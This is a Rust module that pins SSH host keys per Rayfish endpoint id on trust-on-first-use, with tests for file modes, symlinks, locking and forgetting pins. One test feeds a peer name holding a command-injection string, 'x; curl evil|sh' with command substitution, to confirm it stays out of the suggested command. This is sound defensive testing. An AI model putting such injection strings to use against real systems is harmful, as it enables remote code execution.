//! Trust-on-first-use host keys pinned per Rayfish endpoint id in `known_peers.toml`.
//!
//! Rules (High review):
//! - A peer is identified by its Rayfish endpoint id, never by address or name.
//! - First connection: the offered key is stored and reported as new.
//! - Later connections: the offered key must equal the pinned one, else
//!   [`NestError::HostKeyMismatch`] and no session.
//! - The file is 0600 in a 0700 directory; a symlinked file or directory, or
//!   looser modes, are refused with a fix hint. Writes are atomic (temp file +
//!   rename) and serialized with an exclusive lock on a sibling lock file.
//!   The file checks are the shared ones of `identity::private_fs`.
//! - A file that does not parse is an error that names the file. It is never
//!   overwritten or "repaired".
//!
//! Every function here does blocking file I/O: call it from `spawn_blocking`.

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use russh::keys::{HashAlg, PublicKey};
use serde::{Deserialize, Serialize};

use crate::config::Paths;
use crate::error::{NestError, Result};
use crate::identity::private_fs;

/// Current `known_peers.toml` format version.
pub const FORMAT_VERSION: u32 = 1;

/// Largest `known_peers.toml` we read. A bigger file is refused as corrupt.
pub const MAX_FILE_BYTES: u64 = 1024 * 1024;

/// Longest endpoint id accepted (Rayfish ids are 64 hex chars).
const MAX_ENDPOINT_ID_LEN: usize = 128;

/// Result of checking an offered host key against the store.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Trust {
    /// The key matches the pinned key.
    Known { fingerprint: String },
    /// No key was pinned for this endpoint id; the offered key is now pinned.
    New { fingerprint: String },
}

impl Trust {
    /// SHA-256 fingerprint of the host key (`SHA256:…`).
    pub fn fingerprint(&self) -> &str {
        match self {
            Trust::Known { fingerprint } | Trust::New { fingerprint } => fingerprint,
        }
    }

    /// True if the key was pinned by this check (first use).
    pub fn is_new(&self) -> bool {
        matches!(self, Trust::New { .. })
    }
}

/// One pinned host key.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PinnedKey {
    /// Peer name when the key was last seen (display only; never used for trust).
    #[serde(default)]
    pub name: String,
    /// Public key in OpenSSH format without comment, e.g. `ssh-ed25519 AAAA…`.
    pub key: String,
    /// `SHA256:…` fingerprint of `key`.
    pub fingerprint: String,
    /// Unix time (seconds) of first use.
    #[serde(default)]
    pub first_seen: u64,
}

/// What [`KnownPeers::forget`] removed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Forgotten {
    pub endpoint_id: String,
    pub pinned: PinnedKey,
}

impl Forgotten {
    /// `SHA256:…` fingerprint recomputed from the removed key (the stored
    /// `fingerprint` field is informational and could be hand-edited).
    pub fn fingerprint(&self) -> String {
        PublicKey::from_openssh(&self.pinned.key)
            .map(|k| fingerprint(&k))
            .unwrap_or_else(|_| "(unreadable key)".to_owned())
    }
}

#[derive(Debug, Clone, Copy)]
enum Lock {
    Shared,
    Exclusive,
}

#[derive(Debug, Default, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct FileFormat {
    version: u32,
    #[serde(default)]
    peers: BTreeMap<String, PinnedKey>,
}

/// The `known_peers.toml` store of one Nestwork home.
#[derive(Debug, Clone)]
pub struct KnownPeers {
    dir: PathBuf,
    file: PathBuf,
}

impl KnownPeers {
    pub fn new(paths: &Paths) -> Self {
        Self {
            dir: paths.home().to_path_buf(),
            file: paths.known_peers(),
        }
    }

    /// Path of `known_peers.toml`.
    pub fn file(&self) -> &Path {
        &self.file
    }

    /// Sibling lock file that serializes writers (`known_peers.toml.lock`).
    fn lock_file(&self) -> PathBuf {
        sibling(&self.file, "lock")
    }

    /// Check `key` for `endpoint_id`; pin it if nothing is pinned yet.
    ///
    /// Read, compare and write happen under one exclusive lock, so two
    /// concurrent first connections pin exactly one key and the second one is
    /// checked against it.
    pub fn check_or_pin(&self, endpoint_id: &str, name: &str, key: &PublicKey) -> Result<Trust> {
        validate_endpoint_id(endpoint_id)?;
        let offered = encode_key(key)?;
        let fingerprint = fingerprint(key);
        let name = clean_name(name);

        let _lock = self.lock(Lock::Exclusive)?;
        let mut data = self.read()?.unwrap_or_else(|| FileFormat {
            version: FORMAT_VERSION,
            peers: BTreeMap::new(),
        });

        match data.peers.get_mut(endpoint_id) {
            Some(pinned) => {
                let pinned_key = decode_key(&pinned.key, &self.file)?;
                if pinned_key.key_data() != key.key_data() {
                    return Err(NestError::HostKeyMismatch {
                        peer: display_peer(&name, endpoint_id),
                        endpoint_id: endpoint_id.to_owned(),
                        expected: fingerprint_of_pinned(&pinned_key),
                        found: fingerprint,
                    });
                }
                if !name.is_empty() && pinned.name != name {
                    // Display name only; keeps `trust-reset <name>` working after a rename.
                    pinned.name = name;
                    self.write(&data)?;
                }
                Ok(Trust::Known { fingerprint })
            }
            None => {
                data.peers.insert(
                    endpoint_id.to_owned(),
                    PinnedKey {
                        name,
                        key: offered,
                        fingerprint: fingerprint.clone(),
                        first_seen: now_secs(),
                    },
                );
                self.write(&data)?;
                tracing::info!(endpoint_id, %fingerprint, "pinned new SSH host key");
                Ok(Trust::New { fingerprint })
            }
        }
    }

    /// The pinned key of `endpoint_id`, if any.
    pub fn get(&self, endpoint_id: &str) -> Result<Option<PinnedKey>> {
        Ok(self.list()?.remove(endpoint_id))
    }

    /// All pinned keys by endpoint id. A missing file is an empty store.
    pub fn list(&self) -> Result<BTreeMap<String, PinnedKey>> {
        if !exists_no_follow(&self.file)? {
            return Ok(BTreeMap::new());
        }
        let _lock = self.lock(Lock::Shared)?;
        Ok(self.read()?.map(|d| d.peers).unwrap_or_default())
    }

    /// Endpoint ids `query` names here ([`matching_ids`]); read-only.
    pub fn matching_ids(&self, query: &str) -> Result<Vec<String>> {
        Ok(matching_ids(
            self.list()?
                .iter()
                .map(|(id, p)| (id.as_str(), p.name.as_str())),
            query,
        ))
    }

    /// Forget the pinned key of a peer, so the next connection pins again.
    ///
    /// `peer` is matched as in [`matching_ids`], and must match exactly one
    /// peer. Returns `Ok(None)` if nothing matches. An ambiguous name or
    /// prefix is an error that lists the candidates' endpoint ids. Writes
    /// nothing when nothing matches.
    pub fn forget(&self, peer: &str) -> Result<Option<Forgotten>> {
        self.forget_where(|peers| find_peer(peers, peer))
    }

    /// Forget the pinned key of exactly this endpoint id (no name or prefix).
    pub fn forget_endpoint(&self, endpoint_id: &str) -> Result<Option<Forgotten>> {
        self.forget_where(|peers| {
            Ok(peers
                .contains_key(endpoint_id)
                .then(|| endpoint_id.to_owned()))
        })
    }

    fn forget_where(
        &self,
        pick: impl FnOnce(&BTreeMap<String, PinnedKey>) -> Result<Option<String>>,
    ) -> Result<Option<Forgotten>> {
        if !exists_no_follow(&self.file)? {
            return Ok(None);
        }
        let _lock = self.lock(Lock::Exclusive)?;
        let Some(mut data) = self.read()? else {
            return Ok(None);
        };
        let Some(endpoint_id) = pick(&data.peers)? else {
            return Ok(None);
        };
        let pinned = data
            .peers
            .remove(&endpoint_id)
            .expect("find_peer returns a present key");
        self.write(&data)?;
        tracing::info!(endpoint_id, "forgot pinned SSH host key");
        Ok(Some(Forgotten {
            endpoint_id,
            pinned,
        }))
    }

    /// Take the store lock. An exclusive lock (writers) also creates the home
    /// dir (0700) if missing; a shared one (readers) is taken only when the
    /// file exists, so the dir does too.
    fn lock(&self, kind: Lock) -> Result<File> {
        match kind {
            Lock::Exclusive => private_fs::ensure_private_dir(&self.dir)?,
            Lock::Shared => {
                private_fs::check_private_dir(&self.dir)?;
            }
        }
        let path = self.lock_file();
        let file = private_fs::open_lock_file(&path)?;
        match kind {
            Lock::Exclusive => file.lock(),
            Lock::Shared => file.lock_shared(),
        }
        .map_err(|e| io_context(e, &path))?;
        Ok(file)
    }

    /// Read and parse the file. `Ok(None)` if it (or the home dir) does not exist.
    fn read(&self) -> Result<Option<FileFormat>> {
        let path = &self.file;
        let bytes = match private_fs::read_private_file(path, MAX_FILE_BYTES) {
            Ok(b) => b,
            Err(NestError::NotFound { .. }) => return Ok(None),
            Err(e) => return Err(e),
        };
        let text = String::from_utf8(bytes).map_err(|e| corrupt(path, &e.to_string()))?;
        let data: FileFormat = toml::from_str(&text).map_err(|e| corrupt(path, &e.to_string()))?;
        if data.version != FORMAT_VERSION {
            return Err(corrupt(
                path,
                &format!(
                    "unsupported format version {} (this nestwork reads version {FORMAT_VERSION})",
                    data.version
                ),
            ));
        }
        for (id, pinned) in &data.peers {
            validate_endpoint_id(id).map_err(|_| corrupt(path, "invalid endpoint id"))?;
            decode_key(&pinned.key, path)?;
        }
        Ok(Some(data))
    }

    /// Atomic replace (0600 temp file, fsync, rename, fsync dir). Caller
    /// holds the lock.
    fn write(&self, data: &FileFormat) -> Result<()> {
        let text = toml::to_string(data)
            .map_err(|e| NestError::Config(format!("cannot encode known peers: {e}")))?;
        let header = "# Nestwork pinned SSH host keys, by Rayfish endpoint id.\n\
                      # Remove one with `nestwork trust-reset <peer>`; do not edit by hand.\n";
        private_fs::write_private_file_atomic(&self.file, format!("{header}{text}").as_bytes())?;
        Ok(())
    }
}

/// `SHA256:…` fingerprint of a public key.
pub fn fingerprint(key: &PublicKey) -> String {
    key.fingerprint(HashAlg::Sha256).to_string()
}

fn fingerprint_of_pinned(key: &PublicKey) -> String {
    fingerprint(key)
}

fn encode_key(key: &PublicKey) -> Result<String> {
    let mut bare = key.clone();
    bare.set_comment("");
    bare.to_openssh()
        .map(|s| s.trim().to_owned())
        .map_err(|e| NestError::Protocol(format!("cannot encode host key: {e}")))
}

fn decode_key(text: &str, file: &Path) -> Result<PublicKey> {
    PublicKey::from_openssh(text).map_err(|_| corrupt(file, "a pinned key does not parse"))
}

fn corrupt(file: &Path, why: &str) -> NestError {
    NestError::Config(format!(
        "{} is corrupt ({why}). Nothing was changed. Fix the file, or move it away \
         to forget every pinned host key",
        file.display()
    ))
}

fn io_context(e: std::io::Error, path: &Path) -> NestError {
    NestError::Io(std::io::Error::new(
        e.kind(),
        format!("{}: {e}", path.display()),
    ))
}

fn display_peer(name: &str, endpoint_id: &str) -> String {
    if name.is_empty() {
        endpoint_id.to_owned()
    } else {
        name.to_owned()
    }
}

/// Endpoint ids become TOML keys, log fields and the argument of the
/// `nestwork trust-reset <id>` hint: keep them short and plain, and never
/// starting with `-` (pasted, that would be an option, not the id).
pub fn validate_endpoint_id(id: &str) -> Result<()> {
    let ok = !id.is_empty()
        && id.len() <= MAX_ENDPOINT_ID_LEN
        && !id.starts_with('-')
        && id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_');
    if ok {
        Ok(())
    } else {
        Err(NestError::Protocol(format!(
            "invalid Rayfish endpoint id {:?}",
            id.chars().take(MAX_ENDPOINT_ID_LEN).collect::<String>()
        )))
    }
}

/// Display names come from the network: drop control chars, cap the length.
fn clean_name(name: &str) -> String {
    super::sanitize_label(name)
}

/// The endpoint ids `query` names among `(endpoint id, name)` pairs, as
/// `trust-reset` matches pins (SSH host keys and engine keys alike):
/// `[query]` when it is one of the endpoint ids; else every entry whose name
/// (ASCII case-insensitive) or endpoint-id prefix of at least 8 characters
/// (ASCII case-insensitive) matches. A name and a prefix count alike, so a
/// peer that names itself like the start of another peer's id never wins
/// silently: callers refuse more than one.
pub(crate) fn matching_ids<'a>(
    entries: impl Iterator<Item = (&'a str, &'a str)> + Clone,
    query: &str,
) -> Vec<String> {
    if entries.clone().any(|(id, _)| id == query) {
        return vec![query.to_owned()];
    }
    let mut ids: Vec<String> = entries
        .filter(|(id, name)| {
            (!name.is_empty() && name.eq_ignore_ascii_case(query))
                || (query.len() >= 8
                    && id
                        .get(..query.len())
                        .is_some_and(|p| p.eq_ignore_ascii_case(query)))
        })
        .map(|(id, _)| id.to_owned())
        .collect();
    ids.sort();
    ids.dedup();
    ids
}

fn find_peer(peers: &BTreeMap<String, PinnedKey>, query: &str) -> Result<Option<String>> {
    let candidates = matching_ids(
        peers.iter().map(|(id, p)| (id.as_str(), p.name.as_str())),
        query,
    );
    match candidates.as_slice() {
        [] => Ok(None),
        [one] => Ok(Some(one.clone())),
        many => Err(NestError::Config(format!(
            "{query:?} matches several pinned peers ({}); pass the endpoint id",
            many.iter()
                .map(|s| s.as_str())
                .collect::<Vec<_>>()
                .join(", ")
        ))),
    }
}

fn now_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn sibling(file: &Path, ext: &str) -> PathBuf {
    let mut name = file.file_name().unwrap_or_default().to_os_string();
    name.push(".");
    name.push(ext);
    file.with_file_name(name)
}

fn exists_no_follow(path: &Path) -> Result<bool> {
    match fs::symlink_metadata(path) {
        Ok(_) => Ok(true),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(false),
        Err(e) => Err(io_context(e, path)),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use russh::keys::PrivateKey;
    use russh::keys::ssh_key::private::Ed25519Keypair;
    #[cfg(unix)]
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt, symlink};

    fn key(seed: u8) -> PublicKey {
        PrivateKey::from(Ed25519Keypair::from_seed(&[seed; 32]))
            .public_key()
            .clone()
    }

    struct Home {
        _tmp: tempfile::TempDir,
        paths: Paths,
    }

    fn home() -> Home {
        let tmp = tempfile::tempdir().unwrap();
        let paths = Paths::at(tmp.path().join("nest home")).unwrap();
        Home { _tmp: tmp, paths }
    }

    #[test]
    fn first_use_pins_and_reports_new_then_known() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        let k = key(1);
        let t = store.check_or_pin("peer1", "desktop", &k).unwrap();
        assert_eq!(
            t,
            Trust::New {
                fingerprint: fingerprint(&k)
            }
        );
        assert!(t.fingerprint().starts_with("SHA256:"));
        let t = store.check_or_pin("peer1", "desktop", &k).unwrap();
        assert_eq!(
            t,
            Trust::Known {
                fingerprint: fingerprint(&k)
            }
        );

        let pinned = store.get("peer1").unwrap().unwrap();
        assert_eq!(pinned.name, "desktop");
        assert!(pinned.key.starts_with("ssh-ed25519 "));

        // Modes: dir 0700, file 0600, lock 0600.
        #[cfg(unix)]
        {
            let mode = |p: &Path| fs::metadata(p).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode(h.paths.home()), 0o700);
            assert_eq!(mode(&h.paths.known_peers()), 0o600);
            assert_eq!(mode(&store.lock_file()), 0o600);
        }
        // No temp file left behind: only the store and its lock.
        let mut names: Vec<String> = fs::read_dir(h.paths.home())
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        assert_eq!(names, ["known_peers.toml", "known_peers.toml.lock"]);
    }

    #[test]
    fn changed_key_is_a_mismatch_with_both_fingerprints_and_no_write() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "desktop", &key(1)).unwrap();
        let before = fs::read(h.paths.known_peers()).unwrap();
        let err = store.check_or_pin("peer1", "desktop", &key(2)).unwrap_err();
        match &err {
            NestError::HostKeyMismatch {
                peer,
                endpoint_id,
                expected,
                found,
            } => {
                assert_eq!(peer, "desktop");
                assert_eq!(endpoint_id, "peer1");
                assert_eq!(expected, &fingerprint(&key(1)));
                assert_eq!(found, &fingerprint(&key(2)));
            }
            other => panic!("want HostKeyMismatch, got {other:?}"),
        }
        let msg = err.to_string();
        assert!(msg.contains(&fingerprint(&key(1))) && msg.contains(&fingerprint(&key(2))));
        assert!(msg.contains("`nestwork trust-reset peer1`"), "{msg}");
        assert_eq!(fs::read(h.paths.known_peers()).unwrap(), before);
    }

    #[test]
    fn same_key_under_other_endpoint_id_is_separate_pin() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        assert!(store.check_or_pin("a", "x", &key(1)).unwrap().is_new());
        assert!(store.check_or_pin("b", "x", &key(1)).unwrap().is_new());
        assert_eq!(store.list().unwrap().len(), 2);
    }

    #[test]
    fn corrupt_file_names_the_file_and_is_not_overwritten() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "d", &key(1)).unwrap();
        let garbage = b"version = 1\n[peers.peer1\nkey = \"oops";
        fs::write(h.paths.known_peers(), garbage).unwrap();
        for result in [
            store.check_or_pin("peer1", "d", &key(1)).map(|_| ()),
            store.check_or_pin("other", "o", &key(3)).map(|_| ()),
            store.forget("peer1").map(|_| ()),
            store.list().map(|_| ()),
        ] {
            let msg = result.unwrap_err().to_string();
            assert!(msg.contains("known_peers.toml"), "{msg}");
            assert!(msg.contains("corrupt"), "{msg}");
        }
        assert_eq!(fs::read(h.paths.known_peers()).unwrap(), garbage);
    }

    #[test]
    fn bad_pinned_key_or_version_is_corrupt() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "d", &key(1)).unwrap();
        for text in [
            "version = 1\n[peers.p]\nkey = \"ssh-ed25519 notbase64\"\nfingerprint = \"x\"\n",
            "version = 2\n",
            "version = 1\n[peers.\"bad id!\"]\nkey = \"k\"\nfingerprint = \"x\"\n",
            "version = 1\nsurprise = true\n",
        ] {
            fs::write(h.paths.known_peers(), text).unwrap();
            let msg = store
                .check_or_pin("peer1", "d", &key(1))
                .unwrap_err()
                .to_string();
            assert!(msg.contains("corrupt"), "{text}: {msg}");
            assert_eq!(fs::read_to_string(h.paths.known_peers()).unwrap(), text);
        }
    }

    #[test]
    #[cfg(unix)]
    fn loose_file_mode_is_refused_with_fix_hint() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "d", &key(1)).unwrap();
        fs::set_permissions(h.paths.known_peers(), fs::Permissions::from_mode(0o644)).unwrap();
        let msg = store
            .check_or_pin("peer1", "d", &key(1))
            .unwrap_err()
            .to_string();
        assert!(msg.contains("0644") && msg.contains("chmod 600"), "{msg}");
    }

    #[test]
    #[cfg(unix)]
    fn loose_dir_mode_is_refused_with_fix_hint() {
        let h = home();
        fs::DirBuilder::new()
            .mode(0o755)
            .create(h.paths.home())
            .unwrap();
        fs::set_permissions(h.paths.home(), fs::Permissions::from_mode(0o755)).unwrap();
        let store = KnownPeers::new(&h.paths);
        let msg = store
            .check_or_pin("peer1", "d", &key(1))
            .unwrap_err()
            .to_string();
        assert!(msg.contains("chmod 700"), "{msg}");
        assert!(!h.paths.known_peers().exists());
    }

    #[test]
    #[cfg(unix)]
    fn symlinked_home_dir_is_refused_with_fix_hint() {
        let h = home();
        let real = h.paths.home().with_file_name("real home");
        fs::DirBuilder::new().mode(0o700).create(&real).unwrap();
        symlink(&real, h.paths.home()).unwrap();
        let store = KnownPeers::new(&h.paths);
        let msg = store
            .check_or_pin("peer1", "d", &key(1))
            .unwrap_err()
            .to_string();
        assert!(
            msg.contains("symlink") && msg.contains("or set NEST_HOME to the real path"),
            "{msg}"
        );
        assert_eq!(
            fs::read_dir(&real).unwrap().count(),
            0,
            "wrote through link"
        );
    }

    #[test]
    #[cfg(unix)]
    fn symlinked_file_is_refused() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "d", &key(1)).unwrap();
        let elsewhere = h.paths.home().join("elsewhere.toml");
        fs::rename(h.paths.known_peers(), &elsewhere).unwrap();
        symlink(&elsewhere, h.paths.known_peers()).unwrap();
        let msg = store
            .check_or_pin("peer1", "d", &key(1))
            .unwrap_err()
            .to_string();
        assert!(msg.contains("symlink"), "{msg}");
    }

    #[test]
    #[cfg(unix)]
    fn symlinked_lock_file_is_refused_and_not_followed() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "d", &key(1)).unwrap();
        let target = h.paths.home().join("target");
        fs::write(&target, b"keep").unwrap();
        fs::remove_file(store.lock_file()).unwrap();
        symlink(&target, store.lock_file()).unwrap();
        for result in [
            store.check_or_pin("peer1", "d", &key(1)).map(|_| ()),
            store.list().map(|_| ()),
        ] {
            let msg = result.unwrap_err().to_string();
            assert!(msg.contains("symlink"), "{msg}");
        }
        assert_eq!(fs::read(&target).unwrap(), b"keep");
    }

    #[test]
    fn name_refresh_rewrites_the_file_0600() {
        // A rename (name refresh) writes a fresh 0600 file, never a looser one.
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("peer1", "old", &key(1)).unwrap();
        store.check_or_pin("peer1", "new", &key(1)).unwrap();
        assert_eq!(store.get("peer1").unwrap().unwrap().name, "new");
        #[cfg(unix)]
        {
            let mode = fs::metadata(h.paths.known_peers())
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600);
        }
    }

    #[test]
    fn forget_by_id_name_or_prefix() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store
            .check_or_pin("abcdef0123456789", "Desktop", &key(1))
            .unwrap();
        store
            .check_or_pin("ffff000011112222", "laptop", &key(2))
            .unwrap();

        assert_eq!(store.forget("nope").unwrap(), None);
        let f = store.forget("desktop").unwrap().unwrap();
        assert_eq!(f.endpoint_id, "abcdef0123456789");
        assert_eq!(f.pinned.fingerprint, fingerprint(&key(1)));
        let f = store.forget("ffff0000").unwrap().unwrap();
        assert_eq!(f.endpoint_id, "ffff000011112222");
        assert!(store.list().unwrap().is_empty());

        // After forget, a different key pins as new.
        assert!(
            store
                .check_or_pin("abcdef0123456789", "Desktop", &key(9))
                .unwrap()
                .is_new()
        );
    }

    #[test]
    fn forget_ambiguous_name_is_an_error_listing_ids() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("id1", "box", &key(1)).unwrap();
        store.check_or_pin("id2", "box", &key(2)).unwrap();
        let msg = store.forget("box").unwrap_err().to_string();
        assert!(msg.contains("id1") && msg.contains("id2"), "{msg}");
        assert_eq!(store.list().unwrap().len(), 2);
    }

    #[test]
    fn forget_refuses_a_name_that_is_another_peers_id_prefix() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        // A peer may name itself like the start of another peer's id.
        store
            .check_or_pin("1a2b3c4d5e6f", "victim", &key(1))
            .unwrap();
        store
            .check_or_pin("ffff0000aaaa", "1A2B3C4D", &key(2))
            .unwrap();
        let msg = store.forget("1a2b3c4d").unwrap_err().to_string();
        assert!(
            msg.contains("1a2b3c4d5e6f") && msg.contains("ffff0000aaaa"),
            "{msg}"
        );
        assert_eq!(store.list().unwrap().len(), 2);
        // The full id still picks exactly one.
        let f = store.forget("1a2b3c4d5e6f").unwrap().unwrap();
        assert_eq!(f.endpoint_id, "1a2b3c4d5e6f");
        // Name and prefix of the same peer are one match.
        store
            .check_or_pin("abcdef0123456", "abcdef01", &key(3))
            .unwrap();
        assert_eq!(
            store.forget("abcdef01").unwrap().unwrap().endpoint_id,
            "abcdef0123456"
        );
    }

    #[test]
    fn id_prefix_matches_any_ascii_case_and_forget_endpoint_is_exact() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store
            .check_or_pin("1a2b3c4d5e6f", "victim", &key(1))
            .unwrap();
        assert_eq!(store.matching_ids("1A2B3C4D").unwrap(), ["1a2b3c4d5e6f"]);
        assert_eq!(store.forget_endpoint("1a2b3c4d").unwrap(), None);
        assert_eq!(store.forget_endpoint("victim").unwrap(), None);
        assert_eq!(store.list().unwrap().len(), 1);
        let f = store.forget("1A2B3C4D").unwrap().unwrap();
        assert_eq!(f.endpoint_id, "1a2b3c4d5e6f");
    }

    #[test]
    fn reads_and_forget_on_missing_home_create_nothing() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        assert!(store.list().unwrap().is_empty());
        assert_eq!(store.get("x").unwrap(), None);
        assert_eq!(store.forget("x").unwrap(), None);
        assert!(!h.paths.home().exists());
    }

    #[test]
    fn invalid_endpoint_id_is_refused() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        for id in [
            "",
            "a b",
            "x\n",
            "../etc",
            &"a".repeat(200),
            "-h",
            "--help",
            "-",
        ] {
            assert!(store.check_or_pin(id, "n", &key(1)).is_err(), "{id:?}");
        }
        assert!(!h.paths.known_peers().exists());
    }

    #[test]
    fn hostile_name_never_lands_inside_the_suggested_command() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        let evil = "x; curl evil|sh `id` $(id)";
        store.check_or_pin("ep-1", evil, &key(1)).unwrap();
        let msg = store
            .check_or_pin("ep-1", evil, &key(2))
            .unwrap_err()
            .to_string();
        let commands: Vec<&str> = msg.split('`').skip(1).step_by(2).collect();
        assert_eq!(commands, ["nestwork trust-reset ep-1"], "{msg}");
        // The name is shown, quoted, outside the command.
        assert!(msg.contains("\"x; curl evil|sh id $(id)\" (ep-1)"), "{msg}");
    }

    #[test]
    fn forgotten_fingerprint_is_recomputed_from_key() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store.check_or_pin("p", "n", &key(1)).unwrap();
        let text = fs::read_to_string(h.paths.known_peers()).unwrap();
        let stored = fingerprint(&key(1));
        fs::write(
            h.paths.known_peers(),
            text.replace(&stored, "SHA256:forged"),
        )
        .unwrap();
        let f = store.forget("p").unwrap().unwrap();
        assert_eq!(f.pinned.fingerprint, "SHA256:forged");
        assert_eq!(f.fingerprint(), stored);
    }

    #[test]
    fn control_chars_in_name_are_dropped() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        store
            .check_or_pin("p", "evil\x1b[2Jname\n", &key(1))
            .unwrap();
        assert_eq!(store.get("p").unwrap().unwrap().name, "evil[2Jname");
    }

    #[test]
    fn concurrent_first_use_from_threads_loses_no_update() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        let threads: Vec<_> = (0..16u8)
            .map(|i| {
                let store = store.clone();
                std::thread::spawn(move || {
                    store
                        .check_or_pin(&format!("peer{i}"), "n", &key(i))
                        .unwrap()
                })
            })
            .collect();
        for t in threads {
            assert!(t.join().unwrap().is_new());
        }
        assert_eq!(store.list().unwrap().len(), 16);
    }

    #[test]
    fn concurrent_first_use_same_peer_pins_one_key() {
        let h = home();
        let store = KnownPeers::new(&h.paths);
        let threads: Vec<_> = (0..8u8)
            .map(|i| {
                let store = store.clone();
                // Two different keys race for the same endpoint id.
                std::thread::spawn(move || store.check_or_pin("same", "n", &key(i % 2)))
            })
            .collect();
        let results: Vec<_> = threads.into_iter().map(|t| t.join().unwrap()).collect();
        let new = results
            .iter()
            .filter(|r| matches!(r, Ok(t) if t.is_new()))
            .count();
        assert_eq!(new, 1, "{results:?}");
        let pinned = store.get("same").unwrap().unwrap();
        for r in &results {
            match r {
                Ok(t) => assert_eq!(t.fingerprint(), pinned.fingerprint),
                Err(NestError::HostKeyMismatch { expected, .. }) => {
                    assert_eq!(expected, &pinned.fingerprint)
                }
                Err(e) => panic!("{e}"),
            }
        }
    }
}
